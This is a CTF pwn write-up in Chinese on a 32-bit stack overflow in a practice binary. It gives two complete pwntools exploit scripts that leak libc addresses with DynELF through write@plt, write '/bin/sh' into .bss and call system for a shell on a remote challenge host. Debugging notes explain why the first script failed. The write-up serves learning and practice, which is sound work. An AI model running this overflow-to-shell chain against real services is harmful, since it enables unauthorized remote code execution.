
- [[#依旧checksec|依旧checksec]]
- [[#`main`函数里的`vulnerable_function`函数存在溢出|`main`函数里的`vulnerable_function`函数存在溢出]]
- [[#思考思路：|思考思路：]]
- [[#这里我们就没了思路，傻傻搜了很久libc都不行，于是在网上了解到了DynELF|这里我们就没了思路，傻傻搜了很久libc都不行，于是在网上了解到了DynELF]]
	- [[#这里我们就没了思路，傻傻搜了很久libc都不行，于是在网上了解到了DynELF#DynELF定义：|DynELF定义：]]
- [[#EXP 1：|EXP 1：]]
- [[#EXP 2|EXP 2]]
- [[#EXP 1 失败原因解析|EXP 1 失败原因解析]]
	- [[#EXP 1 失败原因解析#为什么要用 \_start|为什么要用 \_start]]
- [[#EXP 2 解析|EXP 2 解析]]



# 依旧checksec

![Pasted image 20260506195730.png](<../pictures/Pasted image 20260506195730.png>)

# `main`函数里的`vulnerable_function`函数存在溢出

![Pasted image 20260506195803.png](<../pictures/Pasted image 20260506195803.png>)


# 思考思路：

ret2llibc
libcfind/LibcSearcher也不行


# 这里我们就没了思路，傻傻搜了很久libc都不行，于是在网上了解到了DynELF

## DynELF定义：

**DynELF**，是 **pwntools** 里专门用来**无 libc 时找 system、/bin/sh 等关键函数 / 字符串**的神器。
DynELF = **动态解析 ELF 程序内存里的函数 / 字符串**
只要程序有**任意地址读**（比如 write 函数），就能直接找到：
- `system` 函数地址
- `/bin/sh` 字符串地址
- 其他 libc 里的函数

DynELF 只需要你给它一个 **「 leak 泄露函数 」**：

> 告诉我一个内存地址，我帮你读出这个地址的值

然后它会：
1. 遍历程序内存
2. 找到 libc 加载的基址
3. 解析出 `system`、`/bin/sh` 等你要的地址

---







# EXP 1：

```python
#!/usr/bin/env python3
from pwn import *

# 连接远程
io = remote("node5.buuoj.cn", 26753)
# io=process('./a')
elf = ELF("./a")

# 固定地址
vuln = 0x804844B
write_plt = elf.plt["write"]
read_plt = elf.plt["read"]
bss = 0x0804a024

# 填充垃圾数据
padding = b'a' * 0x88 + b'aaaa'

# ==================== DynELF 泄露函数 ====================
def leak(addr):
    payload = padding + p32(write_plt) + p32(vuln) + p32(1) + p32(addr) + p32(4)
    io.sendline(payload)
    data = io.recv(4)
    return data

# 动态查找 system
d = DynELF(leak, elf=elf)
sys_addr = d.lookup("system", "libc")
print("[+] system 地址：", hex(sys_addr))

# ==================== 把 /bin/sh 读入 bss 段 ====================
payload1 = padding + p32(read_plt) + p32(vuln) + p32(0) + p32(bss) + p32(8)
io.sendline(payload1)
io.sendline(b"/bin/sh\x00")

# ==================== 执行 system(/bin/sh) ====================
payload2 = padding + p32(sys_addr) + b'AAAA' + p32(bss)
io.sendline(payload2)

# 拿到 shell
io.interactive()
```


# EXP 2

```python
#!/usr/bin/env python

from pwn import *
from time import sleep
import sys
context.binary = "./a"
elf = context.binary
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

if sys.argv[1] == "l":
    io = process("./a")
else:
    io = remote('node5.buuoj.cn',26753)

def leak(addr):
    payload = flat(cyclic(0x88 + 4), elf.plt['write'], elf.sym['_start'], 1, addr, 4)
    io.send(payload)
    sleep(0.01)
    leaked = io.recv(4)
    info("leaked -> {}".format(leaked))
    return leaked

d = DynELF(leak, elf=ELF('./a'))
system_addr = d.lookup('system', 'libc')
success("system -> {:#x}".format(system_addr))
pause()

#  gdb.attach(io)
payload = flat(cyclic(0x88 + 4), elf.sym['read'], elf.sym['_start'], 0, elf.bss() + 0x500, 8)
io.send(payload)
sleep(0.01)
io.send("/bin/sh\0")
sleep(0.01)

payload = flat(cyclic(0x88 + 4), system_addr, 'aaaa', elf.bss() + 0x500)
io.send(payload)

io.interactive()

```




# EXP 1 失败原因解析


>[!ERROR]
>错误点（改了之后就能跑通）
>1. 用的vuln作为返回地址，应该用_start
>2. 发送/bin/sh的时候用了sendline，应该用send
>3. 发送数据没有间隔，太快了，应该在高并发处加上sleep(0.1)
>

>[!TIP]
>可以适当的在最后payload发送前用pause暂停一下，尤其是在大量测试时


## 为什么要用 \_start

vuln函数会破坏栈，而start则不会

start让程序重新开始，使得栈一直是干净的状态


# EXP 2 解析

flat可以快速构建payload
cyclic能快速生成垃圾填充

核心代码：

```python
d = DynELF(leak, elf=ELF('./a'))
system_addr = d.lookup('system', 'libc')
```

leak是一个能返回泄露地址的函数，以被泄露的地址作为参数